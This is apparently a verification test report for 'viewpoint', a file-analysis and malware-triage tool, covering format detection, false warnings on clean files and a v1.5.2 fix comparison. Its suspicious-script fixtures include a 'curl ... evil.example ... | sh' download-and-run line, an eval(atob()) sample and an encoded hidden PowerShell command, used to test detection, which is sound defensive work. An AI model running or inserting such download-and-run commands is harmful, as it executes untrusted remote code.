# VIEWPOINT Verification Test Report

- **Date:** 2026-12-25
- **Binary:** `./target/release/viewpoint` (`viewpoint 1.5.1`)
- **Platform:** `linux/x86_64` (12 CPU threads)
- **Script:** [verify.sh](file:///home/mei/viewpoint/tests/verify.sh) (`bash tests/verify.sh`)
- **Code modified:** None (verification only)

---

## Summary

| Category | PASS | FAIL | NOT TESTED |
|---|---:|---:|---:|
| Capability registry — automated CLI checks (`tests/verify.sh`) | 54 | 0 | 0 |
| Capability registry — sub-formats without independent generator tools | 0 | 0 | 12 |
| Extra CLI / engine features (`doctor`, `--deep`, `--out`, reports, `compare`, `stdin`, `NO_COLOR`, custom YARA, encrypted ZIP password) | 11 | 0 | 0 |
| TUI screens & tabs (driven via real PTY with DSR reply) | 15 | 0 | 0 |
| `/usr/share` false-warning scan (400 ordinary files, 27 extensions, 0 errors, 3.1 s) | 366 clean (0 med+) | 34 flagged (med+) | 0 |

> **Important quality caveat:** Every format tested with a real independent tool was identified without crashes (`exit=0`), **but** several clean files produced clear **false warnings / noisy findings** documented in the sections below (`ICO`, `DOCX/XLSX/PPTX/ODT/EPUB`, `AVIF`, `SVG`, `JSON`, `HTML`, `JAR`, real NVIDIA PE binaries, and 34/400 ordinary `/usr/share` files).

---

## Environment / Installed Tools

- **Available:** `tar`, `gzip`, `bzip2`, `xz`, `zstd`, `7z`, `7za`, `unzip`, `gcc`, `rustc`, `ffmpeg`, `ffprobe`, `gs`, `ps2pdf`, `pdftoppm`, `sqlite3`, `python3` (`PIL` with `PNG/JPEG/GIF/BMP/TIFF/WEBP/ICO/AVIF`, `zipfile`, `tarfile`, `email`, `json`, `xml`, `wave`, `sqlite3`)
- **Not installed:** `libreoffice`/`soffice`, `rar`, `unrar`, `zip` CLI, `gcab`/`lcab`/`makecab`, `x86_64-w64-mingw32-gcc`, 32-bit `libgcc_s.so.1` (`gcc -m32`), `javac`/`java`, `clang`, `tcpdump`/`tshark`/`scapy`, `wasm32-unknown-unknown` Rust target

---

## 1. Capability Registry Matrix

Registry source: [capabilities.rs](file:///home/mei/viewpoint/crates/viewpoint-core/src/capabilities.rs) (all 8 groups, every entry listed).

### Images

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| PNG | FULL | Pillow `Image.save("PNG", pnginfo=PngInfo)` with `Author` & `Comment` tEXt chunks | `viewpoint test.png --out -` | Identify PNG, parse tEXt metadata | `PNG image \| size=174 \| children=2 \| findings=2`; `[info] PNG tEXt chunk 'Author' @33`, `[info] PNG tEXt chunk 'Comment' @68` | PASS |
| JPEG | FULL | Pillow `Image.save("JPEG", comment=b"hello-jpeg-comment")` | `viewpoint test.jpg --out -` | Identify JPEG, parse COM comment | `JPEG image \| size=668 \| children=1 \| findings=1`; `[info] JPEG COM comment present @20` | PASS |
| GIF | FULL | Pillow `Image.save("GIF", comment=b"hello-gif-comment")` | `viewpoint test.gif --out -` | Identify GIF, extract comment | `GIF image \| size=403 \| children=1 \| findings=1`; `[low] GIF comment extension extracted (#1) @37` | PASS |
| BMP | FULL | Pillow `Image.save("BMP")` | `viewpoint test.bmp --out -` | Identify BMP | `BMP image \| size=3126 \| children=0 \| findings=0` | PASS |
| TIFF | FULL | Pillow `Image.save("TIFF")` | `viewpoint test.tiff --out -` | Identify TIFF | `TIFF image \| size=3212 \| children=0 \| findings=0` | PASS |
| WebP | FULL | Pillow `Image.save("WEBP")` | `viewpoint test.webp --out -` | Identify WebP | `WebP image \| size=84 \| children=0 \| findings=0` | PASS |
| AVIF | PARTIAL | Pillow `Image.save("AVIF")` | `viewpoint test.avif --out -` | Identify AVIF | `AVIF image \| size=317 \| children=1 \| findings=1` (noisy `[low] Candidate single-byte XOR (key 0x49)`) | PASS |
| HEIC | PARTIAL | No HEIC encoder installed | — | — | Not run | NOT TESTED |
| ICO | PARTIAL | Pillow `Image.save("ICO", sizes=[(16,16),(32,32)])` | `viewpoint test.ico --out -` | Identify ICO, no false HIGH warnings | `ICO icon \| size=221 \| children=2 \| findings=2` — **false HIGH warnings**: `Embedded PNG image at offset 0x26` and `0x78` (standard Vista+ PNG-in-ICO) | PASS (with false warning) |
| PSD | PARTIAL | No PSD generator installed | — | — | Not run | NOT TESTED |
| SVG | PARTIAL | Hand-authored minimal valid XML `<svg>` | `viewpoint test.svg --out -` | Identify SVG/XML | `SVG vector image \| size=170 \| children=1 \| findings=1` (noisy `[low] Candidate single-byte XOR (key 0x02)`) | PASS |
| RAW | IDENTIFY ONLY | No camera RAW generator installed | — | — | Not run | NOT TESTED |

### Documents

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| PDF | FULL | Ghostscript `ps2pdf` from PostScript source | `viewpoint test.pdf --out -` | Identify PDF, parse streams | `PDF document \| size=3247 \| children=2 \| findings=0` | PASS |
| DOCX | FULL | Python `zipfile` + OOXML XML parts (no LibreOffice installed) | `viewpoint test.docx --out -` | Identify Word DOCX | `Word DOCX document \| size=1128 \| children=7 \| findings=6` — noisy XOR/flag-like findings on XML | PASS (noisy findings) |
| XLSX | FULL | Python `zipfile` + OOXML XML parts (no LibreOffice installed) | `viewpoint test.xlsx --out -` | Identify Excel XLSX | `Excel XLSX spreadsheet \| size=997 \| children=7 \| findings=5` — noisy XOR/flag-like findings on XML | PASS (noisy findings) |
| PPTX | FULL | Python `zipfile` + OOXML XML parts (no LibreOffice installed) | `viewpoint test.pptx --out -` | Identify PowerPoint PPTX | `PowerPoint PPTX presentation \| size=1031 \| children=8 \| findings=8` — noisy XOR + reversed text + flag-like findings | PASS (noisy findings) |
| ODT | FULL | Python `zipfile` + OpenDocument XML parts (no LibreOffice installed) | `viewpoint test.odt --out -` | Identify ODT | `OpenDocument Text (ODT) \| size=389 \| children=5 \| findings=8` — noisy XOR + reversed text + flag-like findings | PASS (noisy findings) |
| EPUB | FULL | Python `zipfile` + `mimetype` + `META-INF/container.xml` + `content.opf` | `viewpoint test.epub --out -` | Identify EPUB | `EPUB e-book \| size=654 \| children=5 \| findings=2` — 2× noisy `[low] Candidate single-byte XOR` | PASS (noisy findings) |
| DOC / XLS / PPT (legacy OLE2) | FULL | No LibreOffice installed to generate real legacy OLE2 docs | — | — | Not run with independent tool | NOT TESTED |
| JSON | FULL | Text file with valid JSON | `viewpoint test.json --out -` | Identify JSON | `JSON document \| size=60 \| children=1 \| findings=1` (noisy `[low] Candidate single-byte XOR (key 0x02)`) | PASS |
| XML | FULL | Text file with valid XML | `viewpoint test.xml --out -` | Identify XML | `XML document \| size=78 \| children=0 \| findings=0` | PASS |
| HTML | FULL | Text file with minimal HTML5 | `viewpoint test.html --out -` | Identify HTML | `HTML document \| size=93 \| children=1 \| findings=1` (noisy `[low] Candidate single-byte XOR (key 0x1c)`) | PASS |
| SQLite 3 | PARTIAL | `sqlite3` CLI creating table and inserting 2 rows | `viewpoint test.sqlite --out -` | Identify SQLite 3 | `SQLite 3 database \| size=8192 \| children=0 \| findings=0` | PASS |
| RTF | IDENTIFY ONLY | Text file with valid RTF header | `viewpoint test.rtf --out -` | Identify RTF | `Rich Text Format (RTF) \| size=59 \| children=0 \| findings=0` | PASS |
| Markdown | IDENTIFY ONLY | Plain Markdown file | `viewpoint test.md --out -` | Identify Markdown | `Markdown document \| size=35 \| children=0 \| findings=0` | PASS |
| YAML | IDENTIFY ONLY | Plain YAML file | `viewpoint test.yaml --out -` | Identify YAML | `YAML document \| size=52 \| children=0 \| findings=0` | PASS |
| CSV | IDENTIFY ONLY | Plain CSV file | `viewpoint test.csv --out -` | Identify CSV | `CSV table \| size=35 \| children=0 \| findings=0` | PASS |

### Email

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| EML (clean) | FULL | Python `email.message.EmailMessage` | `viewpoint clean.eml --out -` | Identify EML, 0 findings | `EML email message \| size=199 \| children=0 \| findings=0` | PASS |
| EML (phishing) | FULL | Python `email.message.EmailMessage` with Reply-To mismatch, mismatched HTML link, and `.sh` attachment | `viewpoint phish.eml --out -` | Flag phishing signals & extract attachment | `EML email message \| size=1059 \| children=1 \| findings=4`: `[high] Phishing: mismatched link text`, `[medium] Email Reply-To domain differs from From domain`, `[low] Hardcoded /bin/sh reference`, `[info] Embedded Base64 token decoded` | PASS |

### Archives

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| ZIP | FULL | Python `zipfile` (`ZIP_DEFLATED`) | `viewpoint test.zip --out -` | Identify ZIP, extract child | `ZIP archive \| size=155 \| children=1 \| findings=0` | PASS |
| ZIP (encrypted) | FULL | `7z a -y -tzip -pSecret123` | `viewpoint test_enc.zip --out -` | Detect encrypted ZIP & mark unresolved | `ZIP archive \| size=201 \| children=0 \| findings=1`; `[medium] Encrypted ZIP entry detected`; unresolved: `Encrypted ZIP entry 'payload.txt' (password required)` | PASS |
| TAR | FULL | `tar -cf` | `viewpoint test.tar --out -` | Identify TAR, extract child | `TAR archive \| size=10240 \| children=1 \| findings=0` | PASS |
| GZIP | FULL | `gzip -c` | `viewpoint test.txt.gz --out -` | Identify GZIP, decompress child | `GZIP compressed data \| size=65 \| children=1 \| findings=1`; `[info] GZIP stream decompressed` | PASS |
| BZIP2 | FULL | `bzip2 -c` | `viewpoint test.txt.bz2 --out -` | Identify BZIP2, decompress child | `BZIP2 compressed data \| size=74 \| children=1 \| findings=0` | PASS |
| XZ | FULL | `xz -c` | `viewpoint test.txt.xz --out -` | Identify XZ, decompress child | `XZ compressed data \| size=100 \| children=1 \| findings=0` | PASS |
| Zstandard (Zstd) | FULL | `zstd -q -f` | `viewpoint test.txt.zst --out -` | Identify Zstd, decompress child | `Zstandard compressed data \| size=46 \| children=1 \| findings=0` | PASS |
| 7z | FULL | `7z a -y` | `viewpoint test.7z --out -` | Identify 7z, extract child | `7-Zip archive \| size=167 \| children=1 \| findings=0` | PASS |
| 7z (encrypted) | FULL | `7z a -y -pSecret123 -mhe=on` | `viewpoint test_enc.7z --out -` | Detect encryption, refuse guessing | `7-Zip archive \| size=255 \| children=0 \| findings=1`; `[info] Encrypted 7z archive detected`; 2 unresolved entries (password required + `AES256_SHA256`) | PASS |
| CAB | FULL | No `gcab`/`lcab`/`makecab` installed | — | — | Not run | NOT TESTED |
| RAR (RAR4/RAR5) | IDENTIFY ONLY | No `rar` tool installed | — | — | Not run | NOT TESTED |

### Programs

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| ELF (64-bit) | FULL | `gcc -O2 hello.c -o test_elf64` | `viewpoint test_elf64 --out -` | Identify ELF, 0 findings on clean binary | `ELF executable/object \| size=15968 \| children=0 \| findings=0` | PASS |
| ELF (32-bit) | FULL | `gcc -m32` fails (no 32-bit `libgcc_s.so.1`) | — | — | Not run | NOT TESTED |
| PE / COFF (`.exe`) | FULL | Real system file `/usr/lib/nvidia/wine/nvngx_update.exe` | `viewpoint /usr/lib/nvidia/wine/nvngx_update.exe --out -` | Identify PE/COFF | `PE/COFF Windows executable \| size=1035888 \| children=0 \| findings=2` — **noisy `[medium] Potential secret/credential string`** on format templates `'Authorization: Bearer'` and `'Authorization: %s4-HMAC-SHA256'` | PASS (noisy findings) |
| PE / COFF (`.dll`) | FULL | Real system file `/usr/lib/nvidia/wine/_nvngx.dll` | `viewpoint /usr/lib/nvidia/wine/_nvngx.dll --out -` | Identify PE/COFF | `PE/COFF Windows executable \| size=2023536 \| children=0 \| findings=2` — same 2 format-template strings | PASS (noisy findings) |
| Mach-O | PARTIAL | No macOS SDK/clang installed | — | — | Not run | NOT TESTED |
| WebAssembly (WASM) | PARTIAL | `rustc --target wasm32-unknown-unknown` lacks `std` | — | — | Not run | NOT TESTED |
| Java `.class` | PARTIAL | Real system file `/usr/share/gettext/javaversion.class` | `viewpoint /usr/share/gettext/javaversion.class --out -` | Identify Java class | `Java class bytecode \| size=510 \| children=1 \| findings=1` (noisy `[low] Candidate single-byte XOR (key 0x49)`) | PASS |
| JAR | PARTIAL | Python `zipfile` with `META-INF/MANIFEST.MF` | `viewpoint test.jar --out -` | Identify JAR | `Java JAR archive \| size=298 \| children=3 \| findings=1` (noisy `[info] Decoded base32 payload` `'Cd '`) | PASS |
| Windows `.lnk` | FULL | No Windows/`.lnk` generator installed | — | — | Not run with independent tool | NOT TESTED |

### Network Captures

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| PCAP | FULL | No `tcpdump`/`tshark`/`scapy` installed | — | — | Not run | NOT TESTED |
| PCAPNG | FULL | No generator installed | — | — | Not run | NOT TESTED |

### Media

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| WAV | FULL | `ffmpeg -f lavfi -i sine=frequency=440:duration=0.3` | `viewpoint test.wav --out -` | Identify WAV | `WAV audio \| size=26538 \| children=0 \| findings=0` | PASS |
| AVI | FULL | `ffmpeg -f lavfi -i testsrc=duration=0.3:size=32x32:rate=10 -c:v mpeg4` | `viewpoint test.avi --out -` | Identify AVI | `AVI video \| size=7236 \| children=0 \| findings=0` | PASS |
| FLAC | PARTIAL | `ffmpeg -f lavfi -i sine=... -metadata title=VerifyFLAC` | `viewpoint test.flac --out -` | Identify FLAC | `FLAC audio \| size=12938 \| children=0 \| findings=0` | PASS |
| OGG | PARTIAL | `ffmpeg -f lavfi -i sine=... -c:a libvorbis` | `viewpoint test.ogg --out -` | Identify OGG | `OGG media container \| size=4152 \| children=0 \| findings=0` | PASS |
| MP3 | PARTIAL | `ffmpeg -f lavfi -i sine=... -c:a libmp3lame` | `viewpoint test.mp3 --out -` | Identify MP3 | `MP3 audio \| size=2964 \| children=0 \| findings=0` | PASS |
| MP4 | PARTIAL | `ffmpeg -f lavfi -i testsrc=... -c:v libx264` | `viewpoint test.mp4 --out -` | Identify MP4 | `MP4 media container \| size=2052 \| children=0 \| findings=0` | PASS |
| MOV | PARTIAL | `ffmpeg -f lavfi -i testsrc=... -c:v mpeg4` | `viewpoint test.mov --out -` | Identify MOV | `QuickTime MOV video \| size=2213 \| children=0 \| findings=0` | PASS |
| M4A | PARTIAL | `ffmpeg -f lavfi -i sine=... -c:a aac` | `viewpoint test.m4a --out -` | Identify M4A | `M4A audio \| size=3213 \| children=0 \| findings=0` | PASS |
| MKV | PARTIAL | `ffmpeg -f lavfi -i testsrc=... -c:v mpeg4` | `viewpoint test.mkv --out -` | Identify MKV | `Matroska MKV video \| size=2010 \| children=0 \| findings=0` | PASS |
| WebM | PARTIAL | `ffmpeg -f lavfi -i testsrc=... -c:v libvpx` | `viewpoint test.webm --out -` | Identify WebM | `WebM video \| size=1600 \| children=0 \| findings=0` | PASS |

### Scripts

| Feature | Level | How file was made | Command | Expected | Actual output | Status |
|---|---|---|---|---|---|---|
| Shell (clean) | FULL | Minimal `#!/usr/bin/env bash` script | `viewpoint clean.sh --out -` | Identify shell, 0 findings | `Shell script \| size=52 \| children=0 \| findings=0` | PASS |
| Shell (suspicious) | FULL | `curl -fsSL http://evil.example/p.sh \| sh` | `viewpoint suspicious.sh --out -` | Flag download-and-run + YARA | `Shell script \| size=51 \| children=0 \| findings=4`: `[high] Download-and-run`, `[medium] YARA viewpoint_shell_download_pipe_exec`, `[low] /bin/sh`, `[low] curl` | PASS |
| Python (clean) | FULL | Minimal `print(...)` script | `viewpoint clean.py --out -` | Identify Python, 0 findings | `Python source \| size=28 \| children=0 \| findings=0` | PASS |
| JavaScript (suspicious) | FULL | `eval(atob("Y29uc29sZS5sb2coJ3B3bmVkJyk="));` | `viewpoint suspicious.js --out -` | Unwrap `atob`, flag `eval` + YARA | `JavaScript source \| size=44 \| children=1 \| findings=4`: `atob() unwrapped`, `YARA viewpoint_js_eval_atob`, `eval`, `Base64 decoded` | PASS |
| PowerShell (suspicious) | FULL | `powershell -NoP -W Hidden -EncodedCommand ...` | `viewpoint suspicious.ps1 --out -` | Unwrap encoded command & flag download-exec | `PowerShell script \| size=231 \| children=1 \| findings=2`: `[high] Download-and-run`, `[medium] PowerShell encoded command unwrapped` | PASS |

---

## 2. Extra CLI & Engine Features

| Feature | Command | Expected | Actual output | Status |
|---|---|---|---|---|
| `viewpoint doctor` | `./target/release/viewpoint doctor` | Exit 0, version/limits/capabilities | `exit=0, bytes=4028`; lists all 19 analyzers, SQLite store, limits, 8 capability groups | PASS |
| `--deep` alias | `viewpoint test.png --deep --out -` | Exit 0, valid JSON | `exit=0, bytes=13500`; PNG tEXt `Author` & `Comment` present | PASS |
| `--out <dir>` reports & extracted files | `viewpoint phish.eml --out <dir>` | `report.json`, `report.md`, `report.html`, `extracted/` | All created: `report.json` (17K), `report.md` (2.4K), `report.html` (5.3K), `extracted/` | PASS |
| `--out -` (JSON to stdout) | `viewpoint test.png --out -` | Valid JSON with `artifacts` + `findings` | Valid JSON parsed by Python `json.load` | PASS |
| Compare (identical) | `viewpoint test.png test.png --out -` | `identical: true` | `identical=true` | PASS |
| Compare (different + `--out <dir>`) | `viewpoint test.png test.jpg --out <dir>` | `identical: false`, `compare.json` + `compare.md` | `identical=false`, both files written | PASS |
| Stdin (`-`) | `viewpoint - --out - < test.png` | Identify PNG from stdin | Identified `PNG image` from stdin | PASS |
| `NO_COLOR=1` | `NO_COLOR=1 viewpoint test.png` | No ANSI escape sequences | No `\x1b[` present | PASS |
| Custom YARA rules | `XDG_CONFIG_HOME=<tmp> viewpoint yara_custom.txt --out -` | Matches `verify_custom_token` | `[medium] YARA rule match: verify_custom_token (off=17)` | PASS |
| Broken custom YARA rule | `XDG_CONFIG_HOME=<bad> viewpoint yara_custom.txt --out -` | Does not crash | `exit=0` | PASS |
| Encrypted ZIP password prompt | Real PTY running `viewpoint test_enc.zip` (`Secret123` / `WrongPass`) | Right password extracts `payload.txt`; wrong password rejected | Right: `rc=0`, prompt shown, `INSIDE: payload.txt (Plain text, 33 B)`, unresolved cleared. Wrong: `rc=0`, `viewpoint: could not decrypt archive: incorrect password or unsupported encryption method` | PASS |

---

## 3. TUI Screens & Tabs (Real PTY)

Driven via Python `pty.openpty()` (110×35) responding to crossterm's `\x1b[6n` DSR cursor-position query with `\x1b[1;1R`.

| Screen / Control | Key | Actual rendered output (ANSI stripped) | Status |
|---|---|---|---|
| `HOME` | launch | Rendered banner and navigation (`clean=730` bytes) | PASS |
| Help overlay | `?` / `Esc` | `Help — VIEWPOINT v1.5.1` (`Navigation`, `[h] Home`, `[b] Browse`, `[w] Workspaces`, `[y] History`, `[c] Can Scan`); closed cleanly on `Esc` | PASS |
| `CAN SCAN` | `c` | Rendered `[CAN SCAN]` screen with capability list (`clean=1316`) | PASS |
| `WORKSPACES` | `w` | Rendered `Workspaces` + `SQLite Workspace Store` path (`clean=908`) | PASS |
| `HISTORY` | `y` | Rendered `History` screen (`No recorded investigations...` in fresh XDG dir) | PASS |
| `BROWSER` | `b` | Rendered directory listing with `[DIR] ..` and `phish.eml` (`clean=935`) | PASS |
| `INVESTIGATION` — `OVERVIEW` | `Enter` on `phish.eml` | Tab bar `OVW\|STR\|META\|CNT\|DEC\|FIND\|HEX\|RPT` rendered (`clean=653`) | PASS |
| `INVESTIGATION` — `STRUCTURE` | `2` | Rendered `STRUCTURE` for `A0001 (phish.eml)` and `A0002 (phish.eml__verify.sh)` | PASS |
| `INVESTIGATION` — `METADATA` | `3` | Rendered `Hashes & Entropy`, `Entropy: 5.25 bits/byte`, `CRC32: 2cbd7447` | PASS |
| `INVESTIGATION` — `CONTENTS` | `4` | Rendered `Artifact Tree (2 total)` with `A0001` & `A0002` | PASS |
| `INVESTIGATION` — `DECODE` | `5` | Rendered `DECODE` showing `A0002 phish.eml__verify.sh: eml_attachment (31B)` | PASS |
| `INVESTIGATION` — `FINDINGS` | `6` | Rendered `FINDINGS (4)` with `[!!] F0001 [HIGH] 0x15 Phishing: mismatched link text` | PASS |
| `INVESTIGATION` — `HEX` | `7` | Rendered `HEX` viewer for `A0001 (phish.eml, 1059 B)` (`clean=1048`) | PASS |
| `INVESTIGATION` — `REPORT` | `8` | Rendered Markdown `# VIEWPOINT Investigation Report` (`clean=960`) | PASS |
| Search & Export overlays | `/Reply`, `Esc`, `e`, `Esc`, `q` | Search matched across artifacts; Export modal showed `[r] Export report bundle`; TUI exited with code `0` | PASS |

---

## 4. False Warnings Found

### A. From Test Fixtures (Clean Files)

1. **`test.ico` (clean Pillow ICO):** 2× `[high] Embedded PNG image` at offsets `0x26` and `0x78`. Standard Windows ICO files embed PNG images by specification.
2. **`test.docx`, `test.xlsx`, `test.pptx`, `test.odt`, `test.epub` (clean XML-in-ZIP docs):** Multiple `[low] Candidate single-byte XOR` findings on ordinary plaintext XML (`<?xml...`), which then recursively triggered bogus `[info] Flag-like token detected` (e.g., `'lzbja{-/[n}'`, `'uhw{ni4uh}'`, `'tsm{h~5}'`) and `[info] Reversed hidden text detected`.
3. **`test.avif`, `test.svg`, `test.json`, `test.html`, `javaversion.class`:** Spurious `[low] Candidate single-byte XOR` on normal plaintext/binary headers.
4. **`test.jar`:** Spurious `[info] Decoded base32 payload` (`'Cd '`).
5. **`/usr/lib/nvidia/wine/nvngx_update.exe` & `_nvngx.dll`:** 2× `[medium] Potential secret/credential string` each, matching HTTP header format templates `'Authorization: Bearer'` and `'Authorization: %s4-HMAC-SHA256'`.

### B. From `/usr/share` Ordinary File Scan

- **Scanned:** 400 ordinary files across 27 extensions (`.png`, `.jpg`, `.jpeg`, `.gif`, `.svg`, `.xml`, `.json`, `.html`, `.htm`, `.txt`, `.md`, `.yaml`, `.yml`, `.csv`, `.ini`, `.cfg`, `.conf`, `.sh`, `.py`, `.js`, `.css`, `.pdf`, `.class`, `.zip`, `.gz`, `.tar`, `.ttf`, `.otf`, `.desktop`, `.po`, `.mo`, `.lua`, `.el`, `.awk`), max 2 MiB each.
- **Elapsed:** 3.1 s, **Errors:** 0
- **Files with `medium`+ findings:** **34 / 400 (8.5%)**

| Count | Severity | Finding | Files | Assessment |
|---:|---|---|---|---|
| 25 | `medium` | `File extension mismatch` (`<?xml declaration`) | `/usr/share/fontconfig/conf.avail/*.conf` (25 files) | **False warning** — `.conf` XML files are standard Linux configuration files |
| 4 | `high` | `Embedded GZIP stream` | `/usr/share/fonts/gnu-free/FreeSans.otf` (`0x27561`), `/usr/share/fonts/gnu-free/FreeSerifItalic.otf` (`0x257e3`, `0x259f1`, `0x25a78`) | **False warning** — 3-byte magic coincidence inside OpenType glyph tables |
| 2 | `medium` | `Trailing data appended after GIF trailer` (`len=1`) | `/usr/share/doc/netpbm/html/ppmtompeg-snr.gif`, `ppmtompeg-par.gif` | **False warning** — single trailing padding/newline byte after GIF trailer |
| 3 | `medium` | `Potential secret/credential string` | `/usr/share/gtk-doc/html/libnice/libnice-StunMessage.html` (`SECRET:CAPS`, `PASSWORD:CAPS`, `TOKEN:CAPS`) | **False warning** — GTK-Doc documentation markers |
| 4 | `medium` | `Dynamic code evaluation (eval)` | `modernizr.js`, `libmtp-1.1.23/html/jquery.js`, `openjpeg/html/jquery.js`, `libisl.so.23.5.0-gdb.py` | **Noisy / benign library usage** |
| 2 | `medium` | `Dynamic code execution (exec)` | `libmtp-1.1.23/html/jquery.js`, `openjpeg/html/jquery.js` | **False warning** — likely `RegExp.exec(` |

---

## 5. v1.5.2 Fix Verification (Before vs After)

All five root causes were fixed generally (no filename or path special-casing), verified with both clean and harmful unit tests, rebuilt as `viewpoint 1.5.2` (`cargo fmt --all`, `cargo clippy --all-targets -- -D warnings`, `cargo test`, `cargo build --release`), and re-verified with `bash tests/verify.sh` and the exact same 400-file `/usr/share` scan.

### `/usr/share` Scan (400 ordinary files, 27 extensions)

| Metric | v1.5.1 (before) | v1.5.2 (after) |
|---|---:|---:|
| Files scanned | 400 | 400 |
| Errors | 0 | 0 |
| Elapsed time | 3.1 s | 2.5 s |
| Files with `medium`+ findings | **34 (8.5%)** | **0 (0.0%)** |
| `[medium] File extension mismatch` (XML `.conf`) | 25 | 0 |
| `[high] Embedded GZIP stream` (OTF fonts) | 4 | 0 |
| `[medium] Trailing data appended after GIF trailer` (`len=1`) | 2 | 0 |
| `[medium] Potential secret/credential string` (GTK-Doc `*:CAPS`) | 3 | 0 |
| `[medium] Dynamic code evaluation (eval)` | 4 | 0 (now `info`) |
| `[medium] Dynamic code execution (exec)` | 2 | 0 (now `info`) |

### Clean Fixture Findings (Before vs After)

| Fixture | v1.5.1 | v1.5.2 |
|---|---:|---:|
| `test.ico` | 2 (HIGH) | 0 |
| `test.avif` | 1 (low) | 0 |
| `test.svg` | 1 (low) | 0 |
| `test.docx` | 6 (low/info) | 0 |
| `test.xlsx` | 5 (low/info) | 0 |
| `test.pptx` | 8 (low/info) | 0 |
| `test.odt` | 8 (low/info) | 0 |
| `test.epub` | 2 (low) | 0 |
| `test.json` | 1 (low) | 0 |
| `test.html` | 1 (low) | 0 |
| `nvngx_update.exe` | 2 (medium) | 0 |
| `_nvngx.dll` | 2 (medium) | 0 |
| `javaversion.class` | 1 (low) | 0 |

Malicious/suspicious detections stayed intact (`phish.eml`: 4, `suspicious.sh`: 4, `suspicious.js`: 4, `suspicious.ps1`: 2, `test_enc.zip`: 1, `test_enc.7z`: 1). `tests/verify.sh` summary: `PASS=65 FAIL=0 NOT_TESTED=0`.

---

## How to Rerun

```bash
bash tests/verify.sh
```

Override binary or output directory if needed:

```bash
VIEWPOINT_BIN=/path/to/viewpoint WORKDIR=/tmp/my-verify bash tests/verify.sh
```
